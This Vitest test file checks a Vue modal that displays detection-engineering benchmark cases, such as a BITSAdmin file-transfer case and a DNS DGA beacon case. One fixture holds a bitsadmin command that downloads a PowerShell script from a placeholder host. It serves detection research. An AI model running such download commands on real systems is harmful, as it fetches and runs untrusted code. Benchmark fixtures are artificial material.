import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import { mount, flushPromises } from '@vue/test-utils';
import { createPinia, setActivePinia } from 'pinia';
import { createRouter, createMemoryHistory } from 'vue-router';

import AuthoritativeCasesView from '@/views/AuthoritativeCasesView.vue';
import { caseService } from '@/services/caseService';
import type { FrozenE2CaseDetail, FrozenE2CaseSummary } from '@/types/cases';

const MANIFEST_SHA = 'a1b2c3d4e5f60708091011121314151617181920212223242526272829303132';

const BITSADMIN_SUMMARY: FrozenE2CaseSummary = {
  case_id: 'pub_01_otrf_bitsadmin_download',
  case_role: 'POSITIVE_CASE',
  title: 'BITSAdmin Remote File Transfer Execution',
  logsource_category: 'process_creation',
  platform: 'Windows',
  incident_logsource: 'process_creation',
  required_logsource: 'process_creation',
  compiled_logsource: 'process_creation',
  overall_status: 'SUCCEEDED',
  compiled: true,
  provisional_alignment: 'PARTIAL',
  provisional_scope: 'OVERLY_BROAD',
  sied_tp_fp_tn_fn: '0/0/1/0',
  manifest_sha256: MANIFEST_SHA,
  methodology_version: 'task03j_e2_brgdg_v1',
  execution_mode: 'FROZEN_E2_RESEARCH_REPLAY',
  projected_run_id: null,
  projected_rule_id: null,
  limitations: ['Frozen E2 research replay does not perform live LLM inference.'],
};

const DNS_ABSTAIN_SUMMARY: FrozenE2CaseSummary = {
  case_id: 'syn_06_dns_dga_beacon',
  case_role: 'POSITIVE_CASE',
  title: 'DNS DGA Beacon',
  logsource_category: 'dns_query',
  platform: 'Windows',
  incident_logsource: 'dns_query',
  required_logsource: 'dns_query',
  compiled_logsource: null,
  overall_status: 'DETERMINISTIC_PREFLIGHT_ABSTENTION',
  compiled: false,
  provisional_alignment: 'DETERMINISTIC_PREFLIGHT_ABSTENTION',
  provisional_scope: 'NOT_APPLICABLE',
  sied_tp_fp_tn_fn: 'NON_DETERMINATE_ONLY',
  manifest_sha256: MANIFEST_SHA,
  methodology_version: 'task03j_e2_brgdg_v1',
  execution_mode: 'FROZEN_E2_RESEARCH_REPLAY',
  projected_run_id: null,
  projected_rule_id: null,
  limitations: ['Frozen E2 research replay does not perform live LLM inference.'],
};

const BITSADMIN_DETAIL: FrozenE2CaseDetail = {
  ...BITSADMIN_SUMMARY,
  abstained: false,
  manifest_verified: true,
  observed_facts: [
    {
      observation_id: 'obs-pub01_gen_01',
      logsource_category: 'process_creation',
      normalized_fields: {
        Image: 'C:\\Windows\\System32\\bitsadmin.exe',
        ParentImage: 'C:\\Windows\\System32\\cmd.exe',
        CommandLine: 'bitsadmin.exe /transfer /Download http://example.invalid/a.ps1',
        ParentCommandLine: '"C:\\Windows\\System32\\cmd.exe"',
      },
    },
  ],
  reference_guidance: [
    {
      evidence_id: 'relationship--98e2f79a',
      reference_alias: 'R01',
      rank: 1,
      record_kind: 'attack_procedure',
      retrieval_origin: 'FLAT_SHARED_BM25_DENSE_RRF',
      supporting_span: 'Medusa Group used bitsadmin.exe for file transfer.',
    },
  ],
  graph_evidence: [
    { alias: 'G01', node_id: 'analytic:AN0165', record_kind: 'analytic' },
    { alias: 'G02', node_id: 'analytic:AN1252', record_kind: 'analytic' },
    { alias: 'G03', node_id: 'analytic:AN0274', record_kind: 'analytic' },
  ],
  llm_cited_graph_evidence_ids: [],
  requirements: [
    {
      requirement_id: 'REQ_01',
      role: 'ACTOR',
      source_text_span: 'bitsadmin.exe',
      observed_evidence_refs: ['obs-pub01_gen_01'],
      expected_telemetry_semantics: 'process_creation:Image:endswith_or_contains:bitsadmin.exe',
      modality: 'GLOBAL_REQUIRED',
    },
  ],
  canonical_candidates: [
    {
      canonical_candidate_id: 'canon_8d044049d917',
      field: 'Image',
      operator: 'endswith',
      value: '\\bitsadmin.exe',
      has_graph_support: true,
      supporting_reference_ids: ['relationship--98e2f79a', 'analytic:AN0274'],
      representative_candidate_id: 'can_be75247d75',
    },
  ],
  selected_candidate_ids: ['can_be75247d75', 'can_b78fde6c5f'],
  requirement_to_candidate_support: [],
  provider_model: 'gpt-oss:20b',
  dispatch_action: 'NEW_LIVE_REQUEST',
  response_recorded: true,
  inference_latency_seconds: 18.4,
  c0_accepted: true,
  behavioral_verification: { behavioral_status: 'BEHAVIORAL_COVERAGE_VERIFIED_COMPLETE' },
  final_spec_dict: {
    selection_conditions: [
      { selection_id: 'can_be75247d75', field: 'Image', operator: 'endswith', value: '\\bitsadmin.exe' },
      { selection_id: 'can_b78fde6c5f', field: 'CommandLine', operator: 'contains', value: 'transfer' },
    ],
    condition: 'can_b78fde6c5f and can_be75247d75',
  },
  sigma_yaml: 'title: BITSAdmin Remote File Transfer Execution\nstatus: experimental\nlevel: informational\n',
  errors: [],
  sied_events: [
    { event_uid: 'PUB01_01', final_label: 'BENIGN', final_variant_kind: 'BENIGN_CONTROL', replay_status: 'NO_MATCH', reconciled_outcome: 'TN' },
    { event_uid: 'PUB01_02', final_label: 'ATTACK', final_variant_kind: 'SKIPPED', replay_status: 'SKIPPED', reconciled_outcome: 'SKIPPED' },
    { event_uid: 'PUB01_03', final_label: 'ATTACK', final_variant_kind: 'SKIPPED', replay_status: 'SKIPPED', reconciled_outcome: 'SKIPPED' },
  ],
  artifacts: [
    { artifact_id: 'selection_request', name: 'Effective Model Request Payload', artifact_type: 'MODEL_REQUEST_JSON', available: true, sha256: 'a5d6ea8f096fca94b489aaa66f6a077d33693d346e041867a475c93359bfe52c', integrity_status: 'VERIFIED_SHA256' },
    { artifact_id: 'selection_response', name: 'Recorded Model Response', artifact_type: 'MODEL_RESPONSE_JSON', available: true, sha256: 'c8f5dde63a08801e48265108d6813514fb8c19f1167c2b64e3515c2893fc5a29', integrity_status: 'VERIFIED_SHA256' },
  ],
  artifact_hashes: {
    request_sha256: 'a5d6ea8f096fca94b489aaa66f6a077d33693d346e041867a475c93359bfe52c',
    response_sha256: 'c8f5dde63a08801e48265108d6813514fb8c19f1167c2b64e3515c2893fc5a29',
  },
};

const DNS_ABSTAIN_DETAIL: FrozenE2CaseDetail = {
  ...DNS_ABSTAIN_SUMMARY,
  abstained: true,
  abstention_reason: 'DETERMINISTIC_PREFLIGHT_ABSTENTION',
  manifest_verified: true,
  observed_facts: [
    {
      observation_id: 'obs-syn06_gen_01',
      logsource_category: 'dns_query',
      normalized_fields: { QueryName: 'c2-beacon-test.example.invalid' },
    },
  ],
  reference_guidance: [],
  graph_evidence: [],
  llm_cited_graph_evidence_ids: [],
  requirements: [],
  canonical_candidates: [],
  selected_candidate_ids: [],
  requirement_to_candidate_support: [],
  provider_model: 'gpt-oss:20b',
  dispatch_action: 'DETERMINISTIC_PREFLIGHT_ABSTENTION',
  response_recorded: false,
  inference_latency_seconds: null,
  c0_accepted: null,
  behavioral_verification: null,
  final_spec_dict: null,
  sigma_yaml: null,
  errors: [],
  sied_events: [],
  artifacts: [
    { artifact_id: 'selection_response', name: 'Recorded Model Response', artifact_type: 'MODEL_RESPONSE_JSON', available: false, sha256: null, integrity_status: 'NOT_APPLICABLE_PREFLIGHT_ABSTENTION' },
  ],
  artifact_hashes: { request_sha256: '9582bd203295902f377ded0943121facdcbed958ee1880fe1fe57bd52d424282', response_sha256: null },
};

describe('FINAL-05D-R4 Benchmark Case Modal Visualizations & Data Integrity', () => {
  beforeEach(() => {
    setActivePinia(createPinia());
    vi.restoreAllMocks();
  });

  afterEach(() => {
    vi.restoreAllMocks();
  });

  it('renders structured Overview, Evidence & Grounding, Rule & Verification, Evaluation (1/3 TN), and Artifact Registry without default raw JSON', async () => {
    const router = createRouter({
      history: createMemoryHistory(),
      routes: [{ path: '/cases', component: AuthoritativeCasesView }],
    });
    await router.push('/cases');
    await router.isReady();

    vi.spyOn(caseService, 'listFrozenE2').mockResolvedValue([BITSADMIN_SUMMARY, DNS_ABSTAIN_SUMMARY]);
    vi.spyOn(caseService, 'getFrozenE2Detail').mockImplementation(async (id: string) =>
      id === BITSADMIN_SUMMARY.case_id ? BITSADMIN_DETAIL : DNS_ABSTAIN_DETAIL
    );
    vi.spyOn(caseService, 'listAuthoritative').mockResolvedValue([]);
    const openSpy = vi.spyOn(caseService, 'openFrozenE2');

    const wrapper = mount(AuthoritativeCasesView, { global: { plugins: [router] } });
    await flushPromises();

    // No Open projection button in library
    expect(wrapper.find('[data-testid="open-e2-pub_01_otrf_bitsadmin_download"]').exists()).toBe(false);

    await wrapper.find('[data-testid="inspect-e2-pub_01_otrf_bitsadmin_download"]').trigger('click');
    await flushPromises();
    expect(openSpy).not.toHaveBeenCalled();

    const modal = document.body.querySelector('[data-testid="benchmark-case-modal"]') as HTMLElement;
    const body = document.body.querySelector('[data-testid="modal-scroll-body"]') as HTMLElement;

    // Tab 1: Overview — Parent -> Observed process diagram, no open <details>
    expect(modal.textContent).toContain('What happened in the incident?');
    expect(modal.textContent).toContain('Observed Telemetry Process Relationship');
    expect(modal.textContent).toContain('cmd.exe');
    expect(modal.textContent).toContain('bitsadmin.exe');
    expect(modal.querySelectorAll('details[open]').length).toBe(0);

    // Simulate scroll and switch to Tab 2 -> scrollTop resets to 0
    body.scrollTop = 250;
    (document.body.querySelector('[data-testid="modal-tab-evidence"]') as HTMLButtonElement).click();
    await flushPromises();
    expect(body.scrollTop).toBe(0);
    expect(modal.textContent).toContain('analytic:AN0165');
    expect(modal.textContent).toContain('0 (verified)');
    expect(modal.textContent).toContain('FLAT + GRAPH');

    // Tab 3: Rule & Verification — Boolean logic visualization
    (document.body.querySelector('[data-testid="modal-tab-rule"]') as HTMLButtonElement).click();
    await flushPromises();
    expect(modal.textContent).toContain('\\bitsadmin.exe');
    expect(modal.textContent).toContain('transfer');
    expect(modal.textContent).toContain('AND');

    // Tab 4: Evaluation — 1 / 3 determinate, TN=1, FPR=0.0000 (Denominator: 1 negative event(s)), Precision/Recall N/A
    (document.body.querySelector('[data-testid="modal-tab-evaluation"]') as HTMLButtonElement).click();
    await flushPromises();
    expect(modal.textContent).toContain('1 / 3');
    expect(modal.textContent).toContain('0.0000');
    expect(modal.textContent).toContain('Denominator: 1 negative event(s)');
    expect(modal.textContent).toContain('N/A');

    // Tab 5: Artifacts & Reproducibility — reconciled SHA-256 digests
    (document.body.querySelector('[data-testid="modal-tab-artifacts"]') as HTMLButtonElement).click();
    await flushPromises();
    expect(modal.textContent).toContain('a5d6ea8f096fca94');
    expect(modal.textContent).toContain('c8f5dde63a08801e');
    expect(modal.textContent).toContain('VERIFIED_SHA256');

    // Navigate Next to DNS non-process-creation abstained case
    (document.body.querySelector('[data-testid="modal-next-case"]') as HTMLButtonElement).click();
    await flushPromises();
    (document.body.querySelector('[data-testid="modal-tab-overview"]') as HTMLButtonElement).click();
    await flushPromises();
    expect(modal.textContent).toContain('c2-beacon-test.example.invalid');
    expect(modal.textContent).not.toContain('Observed Telemetry Process Relationship');
    wrapper.unmount();
  });
});
